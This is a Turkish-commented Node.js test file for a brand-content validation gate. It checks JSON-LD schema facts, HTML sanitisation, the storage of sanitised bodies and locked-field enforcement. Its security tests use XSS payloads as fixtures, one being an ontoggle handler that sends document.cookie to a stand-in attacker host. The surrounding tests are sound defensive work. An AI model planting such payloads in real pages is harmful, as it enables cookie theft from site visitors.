/**
 * MARKA DOĞRULAMA KAPISINDAKİ DÖRT ÖLÇÜLMÜŞ KAÇAK (08-19).
 *
 * Dördü de "testler geçiyor, lint temiz, kod okununca doğru duruyor" sınıfından:
 * kapı ayakta görünüyordu ama denetlediği nesne yanlıştı.
 *
 *   1. Doğrulayıcı `seo.schemaJson`"ı HİÇ okumuyordu. Aynı uydurma telefon
 *      `metaDescription`"da bloklanıyor, `schemaJson.telephone` içinde
 *      geçiyordu. JSON-LD tam olarak AI motorlarının OLGU diye okuduğu yüzey,
 *      yani ürünün sattığı söz en çok önemsediği yerde çalışmıyordu.
 *   2. `hadUnsafeContent` gerçek saldırı yükünü "policy" sayıyordu: izin listesi
 *      dışı element ÖZNİTELİK SÜZGECİNDEN ÖNCE açıldığı için üstündeki `on*`
 *      hiç görülmüyordu. Zincirin devamı daha ağır: doğrulama GEÇTİĞİ için
 *      düzeltme koşmuyor, HAM gövde saklanıyor ve dışa aktarılıyordu.
 *   3. (bkz. test/fetch-limits.test.js) Studio analizi var olmayan bir limit
 *      alanı okuyordu.
 *   4. `LOCKABLE_FIELDS` dokuz alan sunuyor, doğrulayıcı üçünü uyguluyordu.
 *      Uygulanmayan bir kilit, olmayan bir korumayı satmaktır.
 *
 * ⚠️ Buradaki testlerin hiçbiri ağ, DB ya da LLM istemiyor (DB yolu fake-prisma).
 */

import { beforeEach, test } from 'node:test';
import assert from 'node:assert/strict';

import prisma from '../services/db/prisma.js';
import { validateDraft, checkLockedFields, collectSchemaStrings } from '../services/brand/validator.js';
import { hadUnsafeContent, sanitizeHtml } from '../services/brand/htmlSanitizer.js';
import { LOCKABLE_FIELDS, PLACEHOLDERS } from '../services/brand/placeholders.js';
import { setLockedFields, upsertBrandProfile } from '../services/brand/brandProfile.js';
import { upsertDocument } from '../services/studio/documentService.js';
import { createRevision } from '../services/studio/revisionService.js';
import { validateRevision } from '../services/studio/validationRunner.js';

const TENANT = 'tenant-marka';

const PROFIL = Object.freeze({
  legalName: 'Örnek Yapı Ltd. Şti.',
  phone: '+90 212 000 00 00',
  email: 'bilgi@ornek.com',
  address: 'Kadıköy, İstanbul',
  serviceAreas: ['İstanbul'],
  offerings: [{ name: 'Çatı yalıtımı', price: '12500 TL' }],
  foundingYear: 2010,
  certifications: [{ name: 'ISO 9001' }],
  warrantyTerms: '2 yıl işçilik garantisi',
  deliveryTerms: '3 iş günü içinde teslimat',
  bannedPhrases: ['en ucuz'],
  disallowedClaims: [],
  lockedFields: [],
});

const kodlar = (sonuc) => sonuc.issues.map((i) => i.code);

beforeEach(() => {
  prisma.__reset();
  prisma.__seed('tenant', [{ id: TENANT, name: 'A', url: 'https://a.example' }]);
});

/* ══════════════════ 1) schemaJson denetleniyor ══════════════════ */

test('SCHEMA: uydurma telefon JSON-LD içinde de bloklanıyor (metin ile AYNI karar)', () => {
  /* Ölçülen kaçak: aynı numara `metaDescription`"da BRAND_PHONE_MISMATCH
     veriyor, `schemaJson.telephone` içinde `passed:true` dönüyordu. İki yüzey
     aynı kararı vermek zorunda; JSON-LD üstelik motorun olgu diye okuduğu
     yüzey ve müşterinin canlı sayfasına üç yoldan da basılıyor. */
  const uydurma = '+90 555 111 22 33';

  const metinde = validateDraft({
    profile: PROFIL,
    seo: { title: 'İletişim', metaDescription: `Bizi ${uydurma} numarasından arayın.` },
  });
  const semada = validateDraft({
    profile: PROFIL,
    seo: {
      title: 'İletişim',
      schemaJson: {
        '@context': 'https://schema.org',
        '@type': 'LocalBusiness',
        name: 'Örnek Yapı',
        address: 'Kadıköy',
        telephone: uydurma,
      },
    },
  });

  assert.ok(kodlar(metinde).includes('BRAND_PHONE_MISMATCH'), 'kurulum: metin yolu zaten yakalıyordu');
  assert.ok(
    kodlar(semada).includes('BRAND_PHONE_MISMATCH'),
    'JSON-LD içindeki uydurma telefon geçiyor: kapalı dünya sözü en önemli yüzeyde çalışmıyor:\n'
    + JSON.stringify(semada.issues, null, 2),
  );
  assert.equal(semada.passed, false);
});

test('SCHEMA: yasaklı ifade, garanti iddiası ve uydurma fiyat JSON-LD"de de yakalanıyor', () => {
  const sonuc = validateDraft({
    profile: { ...PROFIL, warrantyTerms: null },
    seo: {
      title: 'Hizmet',
      schemaJson: {
        '@context': 'https://schema.org',
        '@type': 'Product',
        name: 'Çatı yalıtımı',
        description: 'Şehrin en ucuz çözümü. Kesin sonuç garantisi veriyoruz.',
        offers: { '@type': 'Offer', price: '99999', priceCurrency: 'TRY' },
      },
    },
  });

  const bulunan = kodlar(sonuc);
  for (const beklenen of ['BRAND_BANNED_PHRASE', 'BRAND_GUARANTEE_UNSUPPORTED', 'BRAND_PRICE_MISMATCH']) {
    assert.ok(
      bulunan.includes(beklenen),
      `${beklenen} JSON-LD içinde üretilmedi:\n${JSON.stringify(sonuc.issues, null, 2)}`,
    );
  }
});

test('SCHEMA: `price` + `priceCurrency` ÇİFTİ tek olgu sayılıyor', () => {
  /* JSON-LD"de fiyatın standart yazımı bu ikili. Yaprakları ayıran işaret
     (bkz. OLGU_AYIRACI) iki alanın kazara birleşmesini engelliyor; çifti
     bilerek birleştirmeseydik `price: "99999"` hiçbir para çıkarıcısına
     yakalanmaz, yani uydurma fiyat şemadan sessizce geçerdi. */
  const parcalar = collectSchemaStrings({
    '@type': 'Offer',
    price: '99999',
    priceCurrency: 'TRY',
  });
  assert.ok(parcalar.includes('99999 TRY'), `birleşik fiyat yaprağı yok: ${JSON.stringify(parcalar)}`);
});

test('SCHEMA: makine anahtarları (@type/@context/@id) denetlenen metne GİRMİYOR', () => {
  // `@type` bir olgu beyanı değil, sözlük terimi. Yasaklı ifade araması ona
  // takılsaydı her LocalBusiness şeması bloklanırdı.
  const sonuc = validateDraft({
    profile: { ...PROFIL, bannedPhrases: ['LocalBusiness', 'schema.org'] },
    seo: {
      title: 'X',
      schemaJson: {
        '@context': 'https://schema.org',
        '@type': 'LocalBusiness',
        '@id': 'https://ornek.com/#isletme',
        name: 'Örnek Yapı',
        address: 'Kadıköy',
      },
    },
  });
  assert.ok(
    !kodlar(sonuc).includes('BRAND_BANNED_PHRASE'),
    `makine anahtarı olgu sayılıyor: ${JSON.stringify(sonuc.issues, null, 2)}`,
  );
});

test('SCHEMA: DOĞRU değerlerle dolu gerçekçi bir şema BLOKLANMIYOR (yanlış pozitif nöbeti)', () => {
  /* ⚠️ Bu test düzeltmenin bedelini ölçüyor. İlk yazımda yapraklar `\n` ile
     birleştiriliyordu ve `priceRange: "₺₺"` ile bir sonraki alanın değeri
     ("2010") birleşip "₺2010" diye okunuyordu: DOĞRU bir şemaya iki bloklayıcı
     BRAND_PRICE_MISMATCH. Adres alanları da (`%20` yüzde, `garanti-kosullari`
     slug"ı) yanlış bulgu üretiyordu. */
  const sonuc = validateDraft({
    profile: PROFIL,
    seo: {
      title: 'Örnek Yapı',
      schemaJson: {
        '@context': 'https://schema.org',
        '@type': 'LocalBusiness',
        '@id': 'https://ornek.com/#isletme',
        name: 'Örnek Yapı Ltd. Şti.',
        url: 'https://ornek.com/kampanya%20sayfasi',
        image: 'https://cdn.ornek.com/2015-logo.png',
        telephone: '+90 212 000 00 00',
        email: 'bilgi@ornek.com',
        address: { '@type': 'PostalAddress', streetAddress: 'Kadıköy', addressLocality: 'İstanbul' },
        openingHours: 'Mo-Fr 09:00-18:00',
        priceRange: '₺₺',
        foundingDate: '2010',
        sameAs: ['https://x.com/ornek', 'https://ornek.com/blog/garanti-kosullari'],
        aggregateRating: { '@type': 'AggregateRating', ratingValue: 4.8, reviewCount: 120 },
        makesOffer: [{ '@type': 'Offer', name: 'Çatı yalıtımı', price: '12500', priceCurrency: 'TRY' }],
      },
    },
  });

  const engelleyen = sonuc.issues.filter((i) => i.severity === 'error');
  assert.deepEqual(
    engelleyen.map((i) => `${i.code}:${i.message}`),
    [],
    'doğru değerlerle dolu bir şema bloklanıyor: yanlış pozitif kapıyı kullanılamaz yapar',
  );
});

test('SCHEMA: kilitli alanın DÜZ değeri JSON-LD"de de ihlal', () => {
  // checkLockedFields de aynı kör metni okuyordu; şema ona da ulaşmalı.
  const sonuc = validateDraft({
    profile: { ...PROFIL, lockedFields: ['phone'] },
    seo: {
      title: 'X',
      schemaJson: {
        '@context': 'https://schema.org',
        '@type': 'LocalBusiness',
        name: 'Örnek Yapı',
        address: 'Kadıköy',
        telephone: '+90 212 000 00 00',
      },
    },
    origin: 'GENERATED_DRAFT',
    claims: { services: [], certifications: [], people: [], brands: [] },
  });
  assert.ok(
    sonuc.issues.some((i) => i.code === 'BRAND_LOCKED_FIELD_LITERAL' && i.field === 'phone'),
    `kilitli telefon şemada düz yazılmış ama bulgu yok:\n${JSON.stringify(sonuc.issues, null, 2)}`,
  );
});

/* ══════════════════ 2) güvensiz işaretleme ══════════════════ */

test('GÜVENLİK: açılan elementin `on*` özniteliği GÜVENLİK bulgusu (dört yük)', () => {
  /* Ölçülen kaçak: element öznitelik süzgecinden ÖNCE açılıyordu; element
     gidince `on*` da gidiyor ve 4. adımdaki `security` süzgecine hiç
     ulaşmıyordu. Geriye `{type:'unwrapped', reason:'policy'}` kalıyor,
     `hadUnsafeContent` false dönüyor, doğrulama YEŞİL geçiyordu. */
  const yukler = [
    `<details open ontoggle="fetch('https://saldirgan.example/?c='+document.cookie)">Detay</details>`,
    '<marquee onstart="alert(1)">Kayan</marquee>',
    '<applet code="X.class" onload="alert(1)">Applet</applet>',
    '<portal src="https://saldirgan.example/">Gömülü</portal>',
  ];

  for (const yuk of yukler) {
    const { removed } = sanitizeHtml(yuk);
    assert.equal(
      hadUnsafeContent(removed),
      true,
      `güvenlik bulgusu üretilmedi: ${yuk}\n${JSON.stringify(removed)}`,
    );

    const sonuc = validateDraft({ profile: PROFIL, seo: { title: 'X' }, bodyHtml: yuk });
    assert.equal(sonuc.passed, false, `doğrulama geçti: ${yuk}`);
    assert.ok(kodlar(sonuc).includes('HTML_UNSAFE_CONTENT'), `HTML_UNSAFE_CONTENT yok: ${yuk}`);
  }
});

test('GÜVENLİK: zararsız izinsiz element hâlâ POLİTİKA (08-17 yanlış alarmı geri gelmesin)', () => {
  /* ⚠️ Karşı nöbetçi. Her öznitelik düşüşünü güvenlik saymak, elle
     yapıştırılan hemen her gövdeyi "düzelt ve doğrula" yoluna sokuyordu. */
  const { removed } = sanitizeHtml('<section class="kutu" id="a"><p class="lead">Merhaba</p></section>');
  assert.equal(hadUnsafeContent(removed), false, `zararsız işaretleme güvenlik sayılıyor: ${JSON.stringify(removed)}`);
});

test('GÜVENLİK: gövdenin TAMAMI eriyorsa doğrulama geçmez', () => {
  /* `<frameset>`"i ayrıştırıcı komple düşürüyor: `removed` BOŞ, yani ne
     güvenlik ne politika kaydı var. Kullanıcı dolu bir gövde yazdı, kapı
     "geçti" dedi, teslim edilecek şey boş. */
  const sonuc = validateDraft({
    profile: PROFIL,
    seo: { title: 'X' },
    bodyHtml: '<frameset onload="alert(1)"><frame src="javascript:alert(1)"></frameset>',
  });
  assert.equal(sonuc.passed, false, 'boşalan gövde onaylandı');
  assert.ok(kodlar(sonuc).includes('HTML_EMPTY_AFTER_SANITIZE'), JSON.stringify(sonuc.issues, null, 2));
});

test('TESLİM: doğrulama GEÇSE de kayda TEMİZLENMİŞ gövde yazılıyor', async () => {
  /* ⚠️⚠️ ASIL ZİNCİR BURADA KAPANIYOR. Düzeltme turu yalnız `!passed` iken
     koşuyordu; geçen taslakta HAM gövde saklanıyor ve `manualConnector` onu
     bayt bayt dışa aktarıyordu. Yani kapı A nesnesini onaylıyor, sistem B
     nesnesini teslim ediyordu. */
  await upsertBrandProfile(TENANT, { legalName: 'Örnek Yapı', phone: PROFIL.phone });
  const { document } = await upsertDocument({ tenantId: TENANT, canonicalUrl: 'https://a.example/teslim' });

  const revision = await createRevision({
    tenantId: TENANT,
    documentId: document.id,
    origin: 'HUMAN',
    seo: { title: 'Deneme' },
    bodyHtml: '<p class="lead">Merhaba</p><section data-x="1">Detay</section>',
  });
  assert.match(revision.bodyHtml, /<section/, 'kurulum: ham gövde yazılmış olmalı');

  const { validation } = await validateRevision({ tenantId: TENANT, revisionId: revision.id });
  assert.equal(validation.passed, true, JSON.stringify(validation.issues));

  const taze = await prisma.contentRevision.findFirst({ where: { id: revision.id, tenantId: TENANT } });
  assert.ok(
    !/<section/.test(taze.bodyHtml || ''),
    'KAYITTAKİ gövde hâlâ ham: doğrulanan ile teslim edilen ayrışmış (manualConnector bunu dışa aktarıyor)',
  );
  assert.match(taze.bodyHtml, /Detay/, 'metin kaybolmamalı, yalnız izinsiz işaretleme düşmeli');
  assert.notEqual(taze.contentHash, revision.contentHash, 'gövde değişti ama contentHash eski kaldı');
});

test('TESLİM: düzeltme turu BAŞKA bir sebeple koştuğunda da gövde temizlenmiş yazılıyor', async () => {
  /* ⚠️ İnce kaçak: `autoFix` gövdeyi YALNIZ HTML_UNSAFE_CONTENT bulgusunda
     temizliyor. Tur sırf kilitli telefon değişimi için koşarsa `fix.bodyHtml`
     HAM kalıyor ve "doğrulanan ile teslim edilen" ayrışması o yolda sürüyordu. */
  await upsertBrandProfile(TENANT, { legalName: 'Örnek Yapı', phone: PROFIL.phone });
  await setLockedFields(TENANT, ['phone']);
  const { document } = await upsertDocument({ tenantId: TENANT, canonicalUrl: 'https://a.example/karma' });

  const revision = await createRevision({
    tenantId: TENANT,
    documentId: document.id,
    origin: 'GENERATED_DRAFT',
    claims: { services: [], certifications: [], people: [], brands: [] },
    seo: { title: 'Deneme', metaDescription: `Bizi ${PROFIL.phone} numarasından arayın.` },
    bodyHtml: '<section><p class="lead">Detay metni.</p></section>',
  });

  const { validation, fixesApplied } = await validateRevision({ tenantId: TENANT, revisionId: revision.id });
  assert.equal(validation.passed, true, JSON.stringify(validation.issues));
  assert.ok(fixesApplied.some((f) => f.code === 'BRAND_LOCKED_FIELD_LITERAL'), 'kurulum: kilit düzeltmesi koşmalıydı');

  const taze = await prisma.contentRevision.findFirst({ where: { id: revision.id, tenantId: TENANT } });
  assert.ok(
    !/<section/.test(taze.bodyHtml || ''),
    'düzeltme turu koştuğunda gövde ham kalıyor: doğrulanan ile teslim edilen yine ayrışmış',
  );
  assert.match(taze.bodyHtml, /Detay metni\./);
});

test('TESLİM: gövdeyi BOŞALTAN düzeltme PASSED damgası almıyor', async () => {
  /* `autoFix` güvensiz gövdeyi temizlenmiş hâliyle değiştiriyor; gövdenin
     tamamı güvensizse sonuç boş dize oluyor ve ikinci doğrulama "boş gövde"
     gördüğü için hiçbir bulgu üretmeden geçiyordu: saldırı yükü taşıyan taslak,
     içeriği yok edilerek ONAYLANMIŞ oluyordu. */
  await upsertBrandProfile(TENANT, { legalName: 'Örnek Yapı' });
  const { document } = await upsertDocument({ tenantId: TENANT, canonicalUrl: 'https://a.example/bos' });

  const revision = await createRevision({
    tenantId: TENANT,
    documentId: document.id,
    origin: 'HUMAN',
    seo: { title: 'Deneme' },
    bodyHtml: '<script>alert(1)</script>',
  });

  const { validation, revision: sonrasi } = await validateRevision({ tenantId: TENANT, revisionId: revision.id });
  assert.equal(validation.passed, false, `boş kalan gövde onaylandı: ${JSON.stringify(validation.issues)}`);
  assert.equal(sonrasi.validationState, 'FAILED');
});

/* ══════════════════ 4) kilitli alanlar ══════════════════ */

/** Kilitlenebilir her alan için: profildeki değer + o değeri DÜZ yazan metin. */
const KILIT_ORNEKLERI = Object.freeze({
  phone: { profil: { phone: '+90 212 000 00 00' }, metin: 'Bizi +90 212 000 00 00 numarasından arayın.' },
  email: { profil: { email: 'bilgi@ornek.com' }, metin: 'Yazın: bilgi@ornek.com' },
  address: { profil: { address: 'Kadıköy, İstanbul' }, metin: 'Ofisimiz Kadıköy, İstanbul adresinde.' },
  legalName: { profil: { legalName: 'Örnek Yapı Ltd. Şti.' }, metin: 'Örnek Yapı Ltd. Şti. olarak hizmet veriyoruz.' },
  foundingYear: { profil: { foundingYear: 2010 }, metin: '2010 yılında kurulduk.' },
  warrantyTerms: { profil: { warrantyTerms: '2 yıl işçilik garantisi' }, metin: 'Tüm işlerde 2 yıl işçilik garantisi var.' },
  deliveryTerms: { profil: { deliveryTerms: '3 iş günü içinde teslimat' }, metin: 'Siparişler 3 iş günü içinde teslimat ile gönderilir.' },
});

test('KİLİT: LOCKABLE_FIELDS"teki HER alan gerçekten uygulanıyor', () => {
  /* ⚠️⚠️ BU TESTİN AMACI LİSTEYİ DÜRÜST TUTMAK. Ölçülen kaçak: liste dokuz alan
     sunuyor, doğrulayıcı üçünü uyguluyordu; altısı kilitliyken değerleri
     üretilen metinde düz geçiyor ve SESSİZCE kabul ediliyordu. Panel kullanıcıya
     "bu alanı kilitledim" diyor. Listeye yeni alan eklenirse ya uygulanacak ya
     listeden çıkacak; ikisi de olmazsa bu test kırılır. */
  for (const field of LOCKABLE_FIELDS) {
    const ornek = KILIT_ORNEKLERI[field];
    assert.ok(
      ornek,
      `"${field}" LOCKABLE_FIELDS içinde ama nöbetçi örneği yok. `
      + 'Ya kilidi uygula (validator.checkLockedFields) ya alanı listeden çıkar.',
    );

    const bulgular = checkLockedFields({
      profile: { ...ornek.profil, lockedFields: [field] },
      rawText: ornek.metin,
      origin: 'GENERATED_DRAFT',
    });
    assert.ok(
      bulgular.some((i) => i.code === 'BRAND_LOCKED_FIELD_LITERAL' && i.field === field),
      `"${field}" kilitli ama düz değeri sessizce geçiyor: uygulanmayan kilit, olmayan bir korumayı satmaktır.\n`
      + JSON.stringify(bulgular, null, 2),
    );
  }
});

test('KİLİT: kilitlenebilir her alanın bir YER TUTUCUSU var', () => {
  /* Kilidin tanımı "değeri yazma, yer tutucuyu yaz". Jetonu olmayan bir alan
     kilitlenemez: `offerings`/`certifications` tam bu yüzden listeden çıkarıldı
     (ayrıca aiWriter onları kilit durumuna bakmadan prompt"a tam değeriyle
     veriyordu, yani kilit prompt tarafında da hiçbir şey yapmıyordu). */
  const jetonluAlanlar = new Set(Object.values(PLACEHOLDERS));
  const jetonsuz = LOCKABLE_FIELDS.filter((f) => !jetonluAlanlar.has(f));
  assert.deepEqual(
    jetonsuz,
    [],
    `bu alanların yer tutucusu yok, kilit deterministik olarak uygulanamaz: ${jetonsuz.join(', ')}`,
  );
  for (const cikarilan of ['offerings', 'certifications']) {
    assert.ok(
      !LOCKABLE_FIELDS.includes(cikarilan),
      `"${cikarilan}" geri eklenmiş: jetonu yok, prompt tarafı yok, kapalı dünya zaten koruyor.`,
    );
  }
});

test('KİLİT: yer tutucu kullanıldığında bulgu YOK (yanlış alarm nöbeti)', () => {
  const profil = {
    address: 'Kadıköy, İstanbul',
    legalName: 'Örnek Yapı Ltd. Şti.',
    warrantyTerms: '2 yıl işçilik garantisi',
    deliveryTerms: '3 iş günü içinde teslimat',
    lockedFields: ['address', 'legalName', 'warrantyTerms', 'deliveryTerms'],
  };
  const bulgular = checkLockedFields({
    profile: profil,
    rawText: '[FIRMA_ADI] · [ADRES] · [GARANTI_KOSULLARI] · [TESLIMAT_KOSULLARI]',
    origin: 'GENERATED_DRAFT',
  });
  assert.deepEqual(bulgular, [], `yer tutucu kullanan metin bloklanıyor: ${JSON.stringify(bulgular, null, 2)}`);
});

test('KİLİT: İNSAN yazımında kilit literali bloklamıyor (kural yalnız AI için)', () => {
  // Belgelenmiş kural: insan yazımında değer YAZILABİLİR, yalnız profille
  // EŞLEŞMEK zorunda (o kontrol telefon/e-posta bloklarında).
  const bulgular = checkLockedFields({
    profile: { address: 'Kadıköy, İstanbul', lockedFields: ['address'] },
    rawText: 'Ofisimiz Kadıköy, İstanbul adresinde.',
    origin: 'HUMAN',
  });
  assert.deepEqual(bulgular, []);
});
